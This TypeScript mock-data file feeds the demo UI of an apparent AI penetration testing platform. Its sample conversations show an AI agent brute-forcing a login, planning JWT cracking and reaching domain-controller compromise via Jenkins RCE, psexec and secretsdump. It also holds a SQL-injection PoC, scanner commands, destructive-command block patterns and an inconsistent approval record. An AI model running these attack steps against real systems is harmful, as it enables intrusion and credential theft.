  { id: "1", key: "goals", name: "Goal decomposer", role: "goals", builtin: true, enabled: true, description: "Decomposes task goals into explorable sub-goals", max_turns: 8, mcp_count: 0, skill_count: 1, tool_count: 3 },
  { id: "2", key: "planner", name: "Planner", role: "planner", builtin: true, enabled: true, description: "Reads exploration routes, judges goal completion, generates intents", max_turns: 0, mcp_count: 1, skill_count: 2, tool_count: 9 },
  { id: "3", key: "mainagent", name: "Main agent", role: "mainagent", builtin: true, enabled: true, description: "Human-in-the-loop conversations; injects hints / high-priority intents", max_turns: 0, web_search: true, mcp_count: 2, skill_count: 3, tool_count: 11 },
  { id: "4", key: "worker", name: "Work Agent", role: "worker", builtin: true, enabled: true, description: "Claims intents → runs Kali tools → writes back to the graph", max_turns: 40, run_seconds: 1800, web_search: false, interactive_shell: true, mcp_count: 2, skill_count: 3, tool_count: 14 },
  { id: "5", key: "recon-bot", name: "Recon bot (custom)", role: "custom", builtin: false, enabled: true, description: "Periodically runs passive reconnaissance on new assets", max_turns: 12, mcp_count: 1, skill_count: 1, tool_count: 4 },
];

const promptVars: PromptVar[] = [
  { name: "Goal", description: "Current task goal", example: "Gain admin access to acme.com", source: "runtime" },
  { name: "AssetSummary", description: "Asset graph overview", example: "6 subdomains / 3 IPs / 4 apps / 4 endpoints", source: "distilled" },
  { name: "RouteHint", description: "Exploration route hints", example: "Prioritize the admin and API authorization bypass surfaces", source: "exploration" },
];
const promptVersions: PromptVersion[] = [
  { version: 3, ts: "2026-11-13T10:00:00Z", note: "Strengthen authorization bypass probing guidance", template_text: "You are the ARTEX planner..." },
  { version: 2, ts: "2026-11-08T10:00:00Z", note: "Initial minor tuning", template_text: "You are the ARTEX planner (v2)..." },
];

export function agentDetail(key: string): AgentDetail {
  const a = agents.find((x) => x.key === key) ?? agents[1];
  return {
    agent: a,
    prompt: `You are the ARTEX "${a.name}".\nGoal: {{.Goal}}\nAsset overview: {{.AssetSummary}}\nRoute hint: {{.RouteHint}}\nProceed with the exploration based on the above and write the results back to the graph via tools.`,
    variables: promptVars, versions: promptVersions, visibility: { mcp: [1, 2], skill: ["api-recon", "playwright-cli"] },
    wrapup_prompt: "", wrapup_default: "Time/steps are running out; summarize the confirmed findings and mark intent final states.",
    wrapup_max_turns: 0, wrapup_max_turns_default: 3,
    task_timeout_wrapup_supported: a.key === "worker" || a.key === "planner",
    task_timeout_wrapup_default: "Task timed out; wrap up immediately and persist the current conclusions.",
    task_timeout_wrapup_max_turns_default: 2,
  };
}

// ── MCP, Skills, Tools, Settings, Pool ───────────────────────────────────────
export const mcpServers: MCPServer[] = [
  { id: 1, name: "shodan", transport: "http", url: "https://mcp.shodan.io/sse", args: [], env: {}, enabled: true, tools: ["host_info", "search", "dns_resolve"] },
  { id: 2, name: "playwright", transport: "stdio", command: "npx", args: ["-y", "@playwright/mcp"], env: {}, enabled: true, tools: ["browser_navigate", "browser_click", "browser_snapshot"] },
];
export const mcpToolsById: Record<number, MCPTool[]> = {
  1: [{ name: "host_info", description: "Query Shodan host info for an IP" }, { name: "search", description: "Shodan search" }, { name: "dns_resolve", description: "DNS resolution" }],
  2: [{ name: "browser_navigate", description: "Open a URL in the browser" }, { name: "browser_click", description: "Click an element" }, { name: "browser_snapshot", description: "Capture an accessibility snapshot" }],
};

export const skills: SkillItem[] = [
  { name: "api-recon", description: "Reconnaissance and authorization bypass surface enumeration on REST/GraphQL APIs; use when new API endpoints are discovered.", license: "MIT", mcps: [], files: ["SKILL.md", "scripts/enum.py"], calls: 24, tasks: 6, usage_agents: ["worker", "planner"], last_used: "2026-11-14T09:12:00Z" },
  { name: "playwright-cli", description: "Drives a browser with Playwright for dynamic crawling and screenshots; use when JS-rendered sites need rendering.", mcps: ["playwright"], files: ["SKILL.md"], calls: 7, tasks: 3, usage_agents: ["worker"], last_used: "2026-11-13T21:40:00Z" },
  { name: "scopesentry", description: "Pulls assets from ScopeSentry and merges them into the company scope; use when importing assets in bulk.", files: ["SKILL.md", "assets/mapping.md"], calls: 0, tasks: 0, usage_agents: [] },
];
export const skillCalls: SkillCall[] = [
  { ts: "2026-11-14T09:12:00Z", agent_key: "worker", task_id: 42, session_id: "", args_len: 128 },
  { ts: "2026-11-14T08:03:00Z", agent_key: "planner", task_id: 42, session_id: "", args_len: 0 },
  { ts: "2026-11-13T17:55:00Z", agent_key: "worker", task_id: 37, session_id: "", args_len: 64 },
];
export const missingSkills: MissingSkill[] = [{ skill: "jwt-forge", calls: 3, agents: ["worker"], last_used: "2026-11-14T07:20:00Z" }];

export const tools: Tool[] = [
  { key: "bash", system: true, description: "Runs shell commands in the Kali environment (subject to scope/destructive gates)", schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] }, agents: ["worker", "mainagent"], enabled: true, kind: "builtin", calls: 1842 },
  { key: "report_finding", system: true, description: "Reports a security finding and links it to related nodes", schema: { type: "object", properties: { vulnclass: { type: "string" }, severity: { type: "string" }, summary: { type: "string" }, evidence: { type: "string" } }, required: ["vulnclass", "severity", "summary"] }, agents: ["worker"], enabled: true, kind: "builtin", calls: 96 },
  { key: "upsert_asset", system: true, description: "Writes/updates asset nodes", schema: { type: "object", properties: { type: { type: "string" }, value: { type: "string" } } }, agents: ["worker"], enabled: true, kind: "builtin", calls: 417 },
  { key: "list_goals", system: true, description: "Lists the current task's goals and completion status", schema: { type: "object", properties: {} }, agents: ["planner"], enabled: true, kind: "builtin", calls: 238 },
  { key: "nuclei_scan", system: false, description: "Custom: runs specified templates with nuclei", schema: { type: "object", properties: { target: { type: "string" }, template: { type: "string" } }, required: ["target"] }, agents: ["worker"], enabled: true, kind: "command", exec: { command: "nuclei", args: ["-u", "{{target}}"] }, calls: 31 },
];

export const settings: Settings = {
  traffic_capture: true, agent_traffic_binding: false, llm_record: false, web_search_enabled: true, web_search_backend: "ddgs",
  brave_key_set: false, tavily_key_set: true, keenable_key_set: false, web_search_proxy: "", global_proxy: "",
  python_interpreter: "/usr/bin/python3", workers: 3, llm_pool_enabled: true, llm_pool_bind_fallback: true, noa_compaction: false, unattended_mode: false,
};

export const llmPool: LLMPoolStatus = {
  enabled: true, bind_fallback: true,
  chain: [
    { profile_id: "1", name: "Claude Opus 4.8", model: "claude-opus-4-8", format: "anthropic", priority: 0, active: true, excluded: false, state: "ok", fails: 0, trips: 0, cooldown_secs: 0 },
    { profile_id: "2", name: "DeepSeek V4", model: "deepseek-v4-flash", format: "openai", priority: 10, active: false, excluded: false, state: "tripped", fails: 0, trips: 1, cooldown_secs: 42, last_error: "openai: status 402: insufficient balance", last_at: "2026-11-14T00:10:00Z" },
  ],
};

// ── Intercept ────────────────────────────────────────────────────────────────
export const interceptRules: InterceptRule[] = [
  { id: 1, name: "Destructive commands require approval", enabled: true, priority: 10, match_target: "tool_input", match_type: "regex", pattern: "rm\\s+-rf|mkfs|dd\\s+if=", action: "ask", message: "Destructive command detected; manual approval required", timeout_enabled: true, timeout_seconds: 120, timeout_action: "deny", created_at: "2026-11-08T10:00:00Z", updated_at: "2026-11-08T10:00:00Z" },
  { id: 2, name: "Outbound traffic denied outright", enabled: true, priority: 20, match_target: "tool_input", match_type: "string", pattern: "exfil", action: "deny", message: "Suspected data exfiltration", timeout_enabled: false, timeout_seconds: 0, timeout_action: "deny", created_at: "2026-11-09T10:00:00Z", updated_at: "2026-11-09T10:00:00Z" },
];

export const interceptPending: InterceptPending[] = [
  { id: 101, rule_id: 1, task_id: "t-acme-web", agent_name: "work#3", tool_name: "bash", tool_input: { command: "mysqldump -h 203.0.113.10 -uroot acme_prod > /tmp/dump.sql" }, status: "pending", reason: "Data exfiltration gate: full database export requires manual approval", created_at: "2026-11-14T03:58:00Z" },
];

export const interceptHistory: InterceptApprovalRow[] = [
  { id: 94, task_id: "t-acme-web", agent_name: "work#1", tool_name: "Write", tool_input: { path: "reports/summary.md", content: "# Check summary\n\nThis round of verification is complete; existing evidence and follow-up suggestions are organized." }, status: "allowed", decision_source: "model", decided_by: "model", reason: "[model] Write the existing check conclusions into a local report without modifying business data.", created_at: "2026-11-14T08:00:00Z", decided_at: "2026-11-14T08:00:02Z", conv_title: "", conv_agent_key: "", rule_name: "" },
  { id: 90, rule_id: 1, task_id: "t-acme-web", agent_name: "work#1", tool_name: "bash", tool_input: { command: "dd if=/dev/zero of=/tmp/x" }, status: "denied", reason: "Destructive commands require approval", created_at: "2026-11-13T20:00:00Z", decided_at: "2026-11-13T20:01:00Z", conv_title: "", conv_agent_key: "", rule_name: "Destructive commands require approval" },
  { id: 91, task_id: "t-acme-api", agent_name: "work#2", tool_name: "bash", tool_input: { command: "rm -rf /var/www/html" }, status: "denied", reason: "[model] Delete a target production file (D4)", created_at: "2026-11-13T18:00:00Z", decided_at: "2026-11-13T18:00:05Z", conv_title: "", conv_agent_key: "", rule_name: "" },
  { id: 92, rule_id: 2, task_id: "t-acme-web", agent_name: "work#13", tool_name: "bash", tool_input: { command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc" }, status: "allowed", reason: "Outbound traffic denied outright", created_at: "2026-11-14T00:05:00Z", decided_at: "2026-11-14T00:06:00Z", conv_title: "", conv_agent_key: "", rule_name: "Outbound traffic denied outright" },
  { id: 93, task_id: "t-acme-web", agent_name: "work#7", tool_name: "bash", tool_input: { command: 'mysql -e "DROP TABLE users_bak_0921"' }, status: "pending", reason: "[model] Suspected backup table; cannot confirm whether it is production data", created_at: "2026-11-13T15:14:00Z", conv_title: "", conv_agent_key: "", rule_name: "" },
];

export const interceptDetails: Record<number, InterceptAudit> = {
  94: {
    run_id: "demo-run-report", tool_use_id: "call-write-report", correlation: "exact",
    input_digest: "a3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458ec1234",
    user_message: "Please organize the completed checks and write the conclusions and evidence index into reports/summary.md.\nKeep the items pending verification; do not modify business data.",
    context: [
      { kind: "user", text: "Summarize this round's existing evidence and generate a check summary." },
      { kind: "tool_use", tool: "Read", tool_use_id: "call-read-evidence", text: '{"path":"reports/evidence-index.json"}' },
      { kind: "tool_result", tool: "Read", tool_use_id: "call-read-evidence", text: "Read 3 evidence index entries.\nRecords contain request time, result summary, and local file location." },
    ],
    captured_at: "2026-11-14T08:00:00Z", initial_action: "allow",
    initial_reason: "[model] Write the existing check conclusions into a local report without modifying business data.",
    effective_action: "allow", config_digest: "b4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fd1234",
    profile_id: 1, execution_status: "succeeded", output: "Successfully wrote reports/summary.md\n68 characters written in total.",
    execution_ended_at: "2026-11-14T08:00:03Z",
  },
  93: {
    run_id: "demo-run-review", tool_use_id: "call-pending-review", correlation: "exact",
    input_digest: "c5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670ae1234",
    user_message: "Check the backup table's purpose; confirm before anything involving deletion.",
    context: [], captured_at: "2026-11-13T15:14:00Z", initial_action: "ask",
    initial_reason: "[model] Suspected backup table; cannot confirm whether it is production data.",
    profile_id: 1, execution_status: "not_started",
  },
};

// ── Conversations ────────────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  { id: 1, agent_key: "mainagent", title: "Discussion on the acme admin entry point", llm_profile_id: 1, pinned: true, pinned_at: "2026-11-14T04:00:00Z", created_at: "2026-11-13T10:00:00Z", updated_at: "2026-11-14T03:40:00Z" },
  { id: 2, agent_key: "mainagent", title: "Mapping the API authorization bypass surface", llm_profile_id: 2, created_at: "2026-11-12T16:00:00Z", updated_at: "2026-11-12T17:20:00Z" },
  { id: 3, agent_key: "mainagent", title: "Internal lateral movement · DMZ→domain controller attack path planning", llm_profile_id: 1, created_at: "2026-11-13T15:45:00Z", updated_at: "2026-11-14T00:25:00Z" },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: ([
    [1, "user", "2026-11-13T10:00:00Z", "user", "Where is the admin console, and where should we start?"],
    [2, "mainagent", "2026-11-13T10:00:04Z", "thinking", "Confirm admin.acme.com stack and protections (captcha/rate limit), then choose credential strategy."],
    [3, "mainagent", "2026-11-13T10:00:06Z", "tool_use", "curl -s https://admin.acme.com/login | grep -Eo 'element-ui|captcha|csrf'", undefined, "bash", "c11"],
    [4, "mainagent", "2026-11-13T10:00:08Z", "tool_result", "element-ui\ncsrf", undefined, "bash", "c11", "Element-UI admin console; CSRF token but no captcha."],
    [5, "mainagent", "2026-11-13T10:00:20Z", "tool_use", "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\\n' -d 'username=x&password=y' https://admin.acme.com/login; done", undefined, "bash", "c12"],
    [6, "mainagent", "2026-11-13T10:00:24Z", "tool_result", "401\\n401\\n401\\n401\\n401", undefined, "bash", "c12", "No lockout or captcha; brute-force viable."],
    [7, "mainagent", "2026-11-13T10:00:30Z", "text", "Conclusion: Element-UI admin console, no captcha, no rate limit. Run default credentials first, then top1000 dictionary. High-priority intent injected."],
    [8, "user", "2026-11-14T03:40:00Z", "user", "Did it work?"],
    [9, "mainagent", "2026-11-14T03:40:05Z", "text", "It worked — admin/admin123 logged in; recorded as High finding and proved g1 met. Next: pivot to goal 2."],
  ] as ActSeed[]).map(mkAct),
  2: ([
    [1, "user", "2026-11-12T16:00:00Z", "user", "Help me map api.acme.com's authorization bypass surface."],
    [2, "mainagent", "2026-11-12T16:00:05Z", "thinking", "Probe API auth scheme and key endpoints, then assess IDOR / JWT risks."],
    [3, "mainagent", "2026-11-12T16:00:10Z", "tool_use", "curl -s https://api.acme.com/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'", undefined, "bash", "c21"],
    [4, "mainagent", "2026-11-12T16:00:12Z", "tool_result", '{ "id": 42, "role": "user" }', undefined, "bash", "c21", "Regular user token works."],
    [5, "mainagent", "2026-11-12T16:00:30Z", "tool_use", "echo '<jwt>' | cut -d. -f1 | base64 -d; # inspect the algorithm", undefined, "bash", "c22"],
    [6, "mainagent", "2026-11-12T16:00:31Z", "tool_result", '{"alg":"HS256","typ":"JWT"}', undefined, "bash", "c22", "HS256 symmetric signing; weak key can be cracked offline."],
    [7, "mainagent", "2026-11-12T16:01:00Z", "text", "Two bypass surfaces: (1) /v1/orders?id= numeric IDOR; (2) HS256 JWT offline cracking. Dispatched both intents; IDOR first recommended."],
  ] as ActSeed[]).map(mkAct),
  3: ([
    [1, "user", "2026-11-13T15:45:00Z", "user", "Got the shell; how do we attack the internal network next?"],
    [2, "mainagent", "2026-11-13T15:45:05Z", "thinking", "Escalate locally to root first, then scan internal hosts from DMZ pivot."],
    [3, "mainagent", "2026-11-13T15:45:10Z", "text", "Escalate via sudo python3 to root, then run fscan internally focusing on DC01 and CI/CD servers."],
    [4, "user", "2026-11-13T21:05:00Z", "user", "The internal scan found 3 hosts; Jenkins 8080 is open — promising?"],
    [5, "mainagent", "2026-11-13T21:05:08Z", "tool_use", "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'", undefined, "bash", "c31"],
    [6, "mainagent", "2026-11-13T21:05:12Z", "tool_result", "200", undefined, "bash", "c31", "/script is accessible without auth."],
    [7, "mainagent", "2026-11-13T21:05:20Z", "text", "Promising — unauthenticated Script Console gives direct Groovy RCE. Injected hint to target Jenkins first and inspect credentials store."],
    [8, "user", "2026-11-13T23:25:00Z", "user", "Got the domain account; svc_deploy is in Domain Admins — go straight for the domain controller?"],
    [9, "mainagent", "2026-11-13T23:25:10Z", "text", "Yes. psexec straight to DC01, then secretsdump all domain hashes (pre-allowed in interception rules)."],
    [10, "user", "2026-11-14T00:22:00Z", "user", "Target taken; summarize the attack chain."],
    [11, "mainagent", "2026-11-14T00:22:12Z", "text", "Full kill chain:\n1. .git leak → source + hardcoded creds\n2. shop Fastjson RCE → DMZ shell\n3. sudo escalation → root\n4. internal discovery → DC01/FS01/Jenkins\n5. unauthenticated Jenkins → svc_deploy\n6. Kerberoasting → svc_sql\n7. svc_deploy (Domain Admin) → psexec DC01 → secretsdump\n\nAll four goals met; 17 findings."],
  ] as ActSeed[]).map(mkAct),
};

// ── Coverage & Workspace ─────────────────────────────────────────────────────
export const coverage = {
  enabled: true, scope_rows: 4, denominator: 26, tested: 11, pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 }, { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 }, { type: "ip", total: 3, tested: 1 },
  ],
};

export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    { key: "a:1", kind: "root_domain", label: "acme.com", tested: false, in_scope: false, asset_id: 1, domain: "acme.com", company_id: 1 },
    { key: "a:2", kind: "subdomain", label: "www.acme.com", tested: true, in_scope: true, asset_id: 2, domain: "www.acme.com", root_domain: "acme.com" },
    { key: "a:3", kind: "subdomain", label: "api.acme.com", tested: true, in_scope: true, asset_id: 3, domain: "api.acme.com", root_domain: "acme.com" },
    { key: "a:4", kind: "subdomain", label: "admin.acme.com", tested: false, in_scope: true, asset_id: 4, domain: "admin.acme.com", root_domain: "acme.com" },
    { key: "a:5", kind: "service", label: "www.acme.com", tested: true, in_scope: true, asset_id: 5, domain: "www.acme.com", url: "https://www.acme.com", port: 443, page_title: "Acme home", status_code: 200 },
    { key: "a:6", kind: "endpoint", label: "https://www.acme.com/search", tested: true, in_scope: true, asset_id: 6, url: "https://www.acme.com/search?q=", domain: "www.acme.com" },
    { key: "a:7", kind: "service", label: "api.acme.com", tested: true, in_scope: true, asset_id: 7, domain: "api.acme.com", url: "https://api.acme.com", port: 443, page_title: "API Gateway", status_code: 401 },
    { key: "a:8", kind: "endpoint", label: "https://api.acme.com/v1/orders", tested: false, in_scope: true, asset_id: 8, url: "https://api.acme.com/v1/orders?id=", domain: "api.acme.com" },
    { key: "a:9", kind: "service", label: "admin.acme.com", tested: false, in_scope: true, asset_id: 9, domain: "admin.acme.com", url: "https://admin.acme.com", port: 443, page_title: "Admin login", status_code: 200 },
    { key: "a:10", kind: "ip", label: "203.0.113.10", tested: true, in_scope: true, asset_id: 10, ip: "203.0.113.10", company_id: 1 },
  ],
  edges: [["a:1", "c:1"], ["a:2", "a:1"], ["a:3", "a:1"], ["a:4", "a:1"], ["a:5", "a:2"], ["a:6", "a:5"], ["a:7", "a:3"], ["a:8", "a:7"], ["a:9", "a:4"], ["a:10", "c:1"]].map(([src, dst]) => ({ src, dst })),
};

const NODE_ASSETS: Record<string, number[]> = { fi1: [3], fi2: [2, 4], fi3: [5], fiRce: [4], fiPriv: [19], fiJenkins: [21], i1: [2], i7: [4] };
export const nodeAssetsFor = (nodeId: string): FindingAsset[] => (NODE_ASSETS[nodeId] ?? []).flatMap((id) => (assets.some((c) => c.id === id) ? [assetRef(id)] : []));

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: "SQL injection probing against the www.acme.com search API" },
      { id: 18, kind: "intent", state: "running", summary: "Enumerating object-level authorization bypass (IDOR) on api.acme.com" },
    ],
    facts: [{ id: 34, kind: "fact", state: "confirmed", summary: "The search?q= parameter is injectable; the error echoes a MySQL syntax error" }],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: "[High] SQL injection www.acme.com/search?q=" }],
  };
}

const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [{ name: "t-001", dir: true, size: 0 }, { name: "transcripts", dir: true, size: 0 }, { name: "notes.md", dir: false, size: 96, content: "# Workspace notes\n\n(demo) This is a sample file in the workspace root that can be edited and saved online.\n" }],
  "t-001": [{ name: "i12", dir: true, size: 0 }, { name: "recon.txt", dir: false, size: 64, content: "acme.com\nwww.acme.com\napi.acme.com\nadmin.acme.com\n" }],
  "t-001/i12": [
    { name: "exploit.py", dir: false, size: 220, content: "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.com/search?q=\nimport requests\n\nr = requests.get('https://www.acme.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n" },
    { name: "response.html", dir: false, size: 180, content: "<!-- (demo) captured response body fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n" },
  ],
  transcripts: [{ name: "exp1-worker-i12.jsonl", dir: false, size: 512, content: "(demo) Sample raw LLM conversation log, omitted here." }],
};
const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const now = Date.parse("2026-11-14T03:00:00Z");
  return { path: key, entries: (WS_TREE[key] ?? []).map((it, i) => ({ name: it.name, path: key ? `${key}/${it.name}` : it.name, dir: it.dir, size: it.size, mtime: now - i * 3_600_000 })) };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const f = (WS_TREE[slash >= 0 ? key.slice(0, slash) : ""] ?? []).find((x) => x.name === (slash >= 0 ? key.slice(slash + 1) : key) && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── Command & LLM records ────────────────────────────────────────────────────
export const commandRecords = ([
  [1, "worker-1", "curl -s 'https://www.acme.com/search?q=test'", "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… search results page …</html>", false, "2026-11-03T02:10:00Z"],
  [2, "worker-1", "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs", "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7", false, "2026-11-03T02:12:30Z"],
  [3, "worker-2", "ffuf -u https://api.acme.com/FUZZ -w common.txt -mc 200,401,403", "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]", false, "2026-11-03T02:15:00Z"],
  [4, "worker-2", "nmap -sV -p- 203.0.113.10", "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24", false, "2026-11-03T02:18:00Z"],
  [5, "worker-1", "curl -s https://admin.acme.com/login --data 'user=admin&pass=admin123'", "curl: (28) Operation timed out after 10000 ms", true, "2026-11-03T02:20:00Z"],
] as const).map(([id, worker, cmd, output, is_error, created_at]) => ({ id, exploration_id: 1, worker, tool: "bash", command: JSON.stringify({ command: cmd }), output, is_error, created_at }));

export const llmRecords = ([
  [1, "2026-11-03T02:10:02Z", "exp1-worker-i12", "worker-1", 3210, 8421, 512, 6000, 1200, "ok"],
  [2, "2026-11-03T02:11:40Z", "exp1-planner", "planner", 4180, 12044, 733, 9000, 1500, "ok"],
  [3, "2026-11-03T02:15:20Z", "exp1-worker-i18", "worker-2", 2890, 7311, 421, 5200, 900, "ok"],
  [4, "2026-11-03T02:16:05Z", "exp1-worker-i18", "worker-2", 900, 7600, 0, 5200, 0, "error", "429 Too Many Requests (retried with backoff)"],
] as [number, string, string, string, number, number, number, number, number, string, string?][]).map(([id, ts, session_id, worker, latency_ms, input_tokens, output_tokens, cache_read, cache_write, status, error]) => ({
  id, ts, model: "claude-opus-4-8", profile_name: "Default", session_id, task_id: "t-001", worker, latency_ms, input_tokens, output_tokens, cache_read, cache_write, status, ...(error ? { error } : {}),
}));

const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify({ model: item.model, system: "You are the 'executor' of an authorized penetration testing system… (omitted)", messages: [{ role: "user", content: "Start executing this intent from the system prompt: do only it, produce only facts, stop when done." }], tools: ["bash", "insert_assets", "record_fact", "report_finding"] }, null, 2),
    response_body: JSON.stringify({ stop_reason: item.status === "error" ? "error" : "tool_use", content: [{ type: "text", text: "Probe injection on search?q=; verify with an error-based payload first." }, { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.com/search?q=1%27'" } }], usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens } }, null, 2),
    raw_request: JSON.stringify({ model: item.model, max_tokens: 8192, stream: true, system: [{ type: "text", text: "You are the 'executor' of an authorized penetration testing system… (omitted)", cache_control: { type: "ephemeral" } }], messages: [{ role: "user", content: "Start executing this intent from the system prompt: do only it, produce only facts, stop when done." }], tools: [{ name: "bash", description: "Runs a shell command in the target environment and returns its output.", input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] } }], thinking: { type: "enabled" } }),
    raw_response: [
      `event: message_start\ndata: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      `event: content_block_delta\ndata: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Probe injection on search?q=."}}`,
      `event: content_block_start\ndata: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      `event: content_block_delta\ndata: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.com/search?q=1%27'\\"}"}}`,
      `event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      `event: message_stop\ndata: {"type":"message_stop"}\n`,
    ].join("\n\n"),
  };
}
